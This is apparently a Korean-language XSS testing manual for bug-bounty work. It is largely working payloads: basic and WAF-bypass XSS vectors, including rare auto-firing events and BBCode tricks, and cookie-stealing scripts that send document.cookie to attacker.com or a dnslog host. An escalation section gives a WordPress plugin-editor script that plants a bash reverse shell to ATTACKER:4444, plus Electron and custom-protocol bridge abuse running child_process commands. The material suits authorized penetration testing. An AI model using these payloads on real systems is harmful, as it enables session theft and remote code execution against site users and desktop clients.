> 단축표의 「XSS → RCE」「사용자 정의 프로토콜 → RCE」는 제목으로 검색한다. 영문 첨부 자료 / polyglot 백과는 제거했으며, 마이너 이벤트와 특권 컨텍스트는 그대로 남겨 두었다.
> **아래 payload들은 속도를 높이기 위한 참고용일 뿐 목록 전체가 아니다.** 현장에서 컨텍스트에 맞춰 직접 선택하고 변형한다. 표에 없는 인코딩/이벤트/태그도 그대로 시도한다. 이 절에 수록된 몇 개만 반복 호출하는 것을 금지한다.

## 1. 기존 지식베이스

# XSS 테스트 매뉴얼

## XSS 유형 판단

| 유형 | 특징 |
|------|------|
| 저장형 | payload가 DB에 저장되어 다른 사용자가 접근할 때 트리거 |
| 반사형 | payload가 URL 파라미터에 있으며 클릭 유도 필요 |
| DOM형 | 순수 프런트엔드 처리로 서버를 거치지 않음 |

뚫고 난 뒤에는 `vuln-report-format` 기준으로 등급을 산정하며, 저장형/반사형/DOM형 구분만으로 등급을 올리지 않는다.

---

## 흔한 주입 지점

```
검색창 → 검색 결과 페이지
댓글/게시판
프로필(닉네임, 서명, 소개)
파일명(업로드 후 표시)
404/에러 페이지(URL 파라미터 표시)
메시지 알림 내용
고객센터 채팅
리치 텍스트 에디터
Git / 문서 사이트의 README, Wiki, 이슈, MR 설명(웹과 데스크톱 클라이언트 모두 테스트, §8 XSS→RCE 참고)
데스크톱 클라이언트 사용자 정의 프로토콜(scheme 파라미터에 url / open / openUrl / webview 포함, §8 사용자 정의 프로토콜→RCE 참고)
리다이렉트 파라미터 backUrl / returnUrl / redirect / next (javascript: 또는 javascript%3A + document.write(document.cookie))
리치 텍스트 / BBCode / wiki (`[p]` `[[p]]` `[div]`가 HTML로 변환될 때 속성이 그대로 따라가며, 페이지에 Layui/animate.css가 있으면 기존 애니메이션 class + onanimationstart 부착)
```

---

## 기본 Payload

```html
<!-- 기본 검증 -->
<script>alert(1)</script>
<script>alert(document.domain)</script>

<!-- script 태그 없이 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>

<!-- 속성 주입(속성 닫기) -->
" onmouseover="alert(1)
' onmouseover='alert(1)
"><img src=x onerror=alert(1)>
```

---

## WAF 우회 Payload

```html
<!-- 대소문자 혼용 -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=X ONERROR=alert(1)>

<!-- 이벤트 다양화 -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- 마이너 자동 이벤트: onerror/onload가 제거될 때 사용. 알 수 없는 태그에도 부착 가능. 인라인 스코프에서 cookie는 document.cookie -->
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<!-- 알 수 없는 태그가 제거되면 input으로 교체. content-visibility:auto만 있으면 display:block은 불필요 -->
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
<!-- Popover: style이 제거될 때 이 구문으로 교체. 버튼 클릭 1회 필요. 인라인 URL은 document.URL -->
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>

<!-- 인코딩 -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<a href="javascript:\u0061lert(1)">click</a>

<!-- 주석 분할 -->
<scr<!--주석-->ipt>alert(1)</scr<!--주석-->ipt>

<!-- 백틱 사용 -->
<img src=`x` onerror=alert(1)>
```

---

## Cookie 탈취 Payload

```html
<!-- 공격자 서버로 Cookie 전송 -->
<script>
new Image().src="https://attacker.com/steal?c="+encodeURIComponent(document.cookie)
</script>

<!-- fetch 버전(더 안정적) -->
<script>
fetch("https://attacker.com/steal",{method:"POST",body:document.cookie})
</script>

<!-- SRC 검증(실제 수신 불필요, dnslog만 있으면 됨) -->
<script>
document.write('<img src="http://'+document.cookie.split(';')[0].split('=')[1]+'.your-dnslog.cn">')
</script>
```

---

## DOM XSS 탐색

```javascript
// 위험한 싱크(sink) 검색
search_in_sources("innerHTML")
search_in_sources("document.write")
search_in_sources("eval(")
search_in_sources("location.hash")
search_in_sources("location.search")

// 흔한 DOM XSS 소스
document.location.hash    // # 뒤의 내용
document.location.search  // ? 뒤의 파라미터
document.referrer
window.name
postMessage
```

---

## XSS 증명 방식 (SRC 요구사항)

SRC 제출 시 위험성 증명에 **`alert(1)` 사용을 금지**하며, 다음을 사용한다:

```javascript
// Cookie 읽기 가능 증명
alert(document.cookie)
// 인라인 이벤트에서는 a=alert,a(cookie) 또는 a=alert,a(URL)로 작성 가능(스코프가 곧 document.cookie / document.URL)

// token(localStorage) 읽기 가능 증명
alert(localStorage.getItem('token') || sessionStorage.getItem('token'))

// domain 증명(self-xss가 아님을 증명)
alert(document.domain)
```

---

### 마이너 이벤트 + 인라인 스코프 (`onerror`/`onload` 차단 시)

태그명은 자유다(`c2xh` / `c2xl` 같은 알 수 없는 요소에도 부착 가능). 인라인 이벤트 스코프는 `document`에 접근할 수 있어 `cookie` = `document.cookie`, `URL` = `document.URL`이다. `document` / `alert(1)`을 막으면 `a=alert,a(cookie)` 또는 `a=alert,a(URL)`을 쓴다.

클릭 불필요(`style`이 남아 있을 때):

```html
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
```

알 수 없는 태그가 제거되면 `input` / `p`(또는 기타 화이트리스트 태그)로 바꾼다. `input`에는 보통 `content-visibility:auto`만 있으면 `display:block`까지 쓰지 않아도 된다. `alert(1)`이 통과하면 먼저 그것을 쓰고, 막히면 `a=alert,a(cookie)`로 바꾼다.

리치 텍스트 / BBCode / wiki가 `[p]`, `[[p]]`, `[div]`를 대응 HTML로 변환하면서 속성을 그대로 전달한다면 허용된 태그에 직접 부착한다:

```
[[p oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto][/p]]
[div onmousemove=eval.call`${'al\x65rt(1)'}` style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999][/div]
```

`onmousemove`는 마우스 이동/클릭이 필요하다. `position:fixed`로 화면을 덮는 것은 마우스를 조금만 움직여도 걸리게 하기 위함이다. `eval.call\`...\``는 태그드 템플릿으로 `eval`을 호출하며 `\x65`는 `e`로서 `alert` 리터럴을 피한다. 자동 이벤트가 통한다면 이 구문은 쓰지 않는다.

`onerror`/`onload`가 제거되고 자동 이벤트도 안 먹히면 포인터 이벤트 + 요소를 크게 키워 마우스가 들어가자마자 걸리게 한다(URL 인코딩 형태가 흔함):

```
<svg%20id%3dmySvg%20onpointerenter%3da=alert,a(cookie)%20width%3d10000%20height%3d10000></svg>%2F%2F
```

디코딩하면 `<svg id=mySvg onpointerenter=a=alert,a(cookie) width=10000 height=10000></svg>//`이다. 끝의 `//`는 주입 지점 뒤의 잔여 코드를 주석 처리한다. 가짜 포인트: 이 초대형 svg 영역에 마우스가 들어가지 않음; 태그/이벤트가 제거됨.

페이지에 이미 Layui / animate.css 같은 기존 애니메이션이 로드되어 있다면 라이브러리의 class를 걸고 `onanimationstart`로 자동 발동시키면 `@keyframes`를 직접 쓸 필요가 없다:

```
[div class=layui-anim-up onanimationstart=javascript:alert(1)][/div]
```

이벤트 핸들러에 `javascript:alert(1)`이라고 쓰면 `javascript:`는 JS 레이블(label)이고 뒤의 `alert(1)`은 그대로 실행되며 URL 프로토콜이 아니다. 가짜 포인트: 페이지에 해당 CSS가 없음; class / 이벤트가 제거됨; 애니메이션이 재생되지 않음.

가짜 포인트: 태그명만 바뀌고 속성이 제거됨; 일반 텍스트로 변환됨; 마우스를 움직이지 않음; `style`이 제거돼 작은 영역에 정확히 올려야 함; CSP가 `eval`을 금지함. 앞의 「Life：face」 같은 문구는 본문일 뿐 payload의 일부가 아니다.

`style` / `content-visibility`가 제거되면 Popover로 바꾸며 버튼 클릭이 1회 필요하다. `popovertarget`을 `id`와 맞추면 팝업이 열리기 직전 `onbeforetoggle`이 발동한다:

```html
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>
```

Chrome / Edge를 우선한다. Firefox, Safari는 이 두 API가 반응하지 않는 경우가 많으므로 다른 이벤트로 바꾸며, 이 항목이 막혔다고 끝난 것으로 보지 않는다. Popover 구문은 버튼을 누르지 않았으면 성공으로 치지 않는다.

## 8. XSS → RCE / 사용자 정의 프로토콜 (단축표 포인터 있음)

### XSS → RCE (특권 컨텍스트, 위 Cookie 탈취와 같은 체인의 상위 단계)

저장형/반사형 XSS를 뚫었거나 Electron이 외부 페이지를 특권 창으로 불러온 뒤 확인해야 할 것은 **이 JS가 누구의 프로세스에서 실행되는가**이다. 웹 페이지 안에서는 세션 수준이지만, 플러그인을 쓰거나 로컬 브리지를 호출할 수 있는 곳에 떨어지면 RCE다. 아래 몇 가지는 같은 분류이며 상호 배타적이지 않다.

**웹 관리자 페이지(WordPress 등)**: 관리자 세션 + 플러그인/테마를 수정할 수 있는 에디터. Hello Dolly는 준비된 파일일 뿐 다른 쓰기 가능 진입점도 동일하게 공격한다.

```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?=`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`;?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

**데스크톱 클라이언트(CEF / Electron / 기업용 Git GUI)**: node 브리지 / `nodeIntegration` / `enableRemoteModule` / 노출된 `Buffer`·`require`·`child_process`가 있다면 페이지의 JS가 로컬 프로세스에서 실행된다. payload는 현장에 맞게 고르고(자동 리다이렉트, 외부 링크, 이벤트, 원격 페이지) **특정 gadget 하나만 그대로 베끼지 않는다**. 샌드박스가 단단하면 일반 저장형 XSS로 계속 웹 페이지를 공략하며, 이 경로가 죽었다고 선언하지 않는다.

전달 경로 1(저장형 XSS): README, 이슈, 댓글에 저장된 HTML을 클라이언트가 웹 페이지처럼 렌더링한다. 그룹원/초대 API가 숫자 `user_id`만 받는다면 순차 증가로 초대할 수 있다(`idor-test.md`에 이미 있는 순차 ID + 일괄 쓰기). 상대의 클론 목록이 격리되지 않았다면 내 저장소가 상대 클라이언트에 나타나 README를 여는 순간 트리거된다. 초대 자체는 취약점 본체가 아니며, 클라이언트가 HTML을 특권 XSS로 렌더링한다는 것이 본체다.

### 사용자 정의 프로토콜 → RCE (단축표 포인터 있음)

전달 경로 2(사용자 정의 프로토콜, 저장형 XSS가 먼저 없어도 됨): 클라이언트가 자체 scheme을 등록한다. macOS는 `Info.plist`의 `CFBundleURLSchemes`를, Windows는 설치 시 등록한 프로토콜을 확인하고 패키지 JS에서 `setAsDefaultProtocolClient` / `open-url` / `second-instance`를 검색한다. 프로토콜 파라미터에 `url`, `urlType`, `open`, `openUrl`, `webview`가 보이면 외부 주소를 넣어 본다. 흔한 두 가지 형태(필드명은 현장을 따르며 그대로 베끼지 않는다):

- JSON: `scheme://app/open?params={"url":"http://attacker","urlType":1}`
- 평면형: `scheme://openUrl?url=http://attacker/exp.html`

브라우저 주소창이나 아무 `href`로 열면 시스템이 「이 앱을 여시겠습니까」라고 묻는다. 상대가 한 번 클릭하는 것은 합리적인 상호작용이며 중간자가 필요 없다.

공격 페이지는 먼저 브리지를 탐색한 뒤 계산기를 띄운다. Electron 18+이거나 `remote`가 없다고 멈추지 않는다. 순서: `typeof process` → `typeof require`(`require.toString()`에 `native`가 있어야 진짜) → `window.require` → 없으면 preload 브리지 / `window.electron.ipcRenderer` 확인. `require`로 `child_process`를 직접 쓸 수 있으면 바로 사용하고, 구형 창에서만 다음을 사용한다:

```
const {remote} = require('electron');
remote.require('child_process').exec('open -a Calculator');
```

Windows에서는 명령을 `calc`로 바꾼다. preload가 `ipcRenderer`만 노출하고 명령 호출이 불가능하면 이 브리지는 뚫리지 않은 것이므로 RCE로 기록하지 않는다.

성공 기준: 로컬에서 계산기가 뜨거나 지정한 무해한 명령이 실행됐다. 브라우저에서만 `alert`가 뜨거나, 클라이언트가 렌더링하지 않거나, 「앱 열기」만 뜨고 외부 사이트를 로드하지 않거나, 이동만 하고 실행되지 않으면 실행/저장형 XSS 수준에서 멈추고 RCE로 쓰지 않는다. 프로토콜이 자사 도메인만 열고 `require`와 `remote`가 모두 없다면 이 전달 경로는 여기서 끝내고 전달 경로 1이나 웹 면을 공략한다.
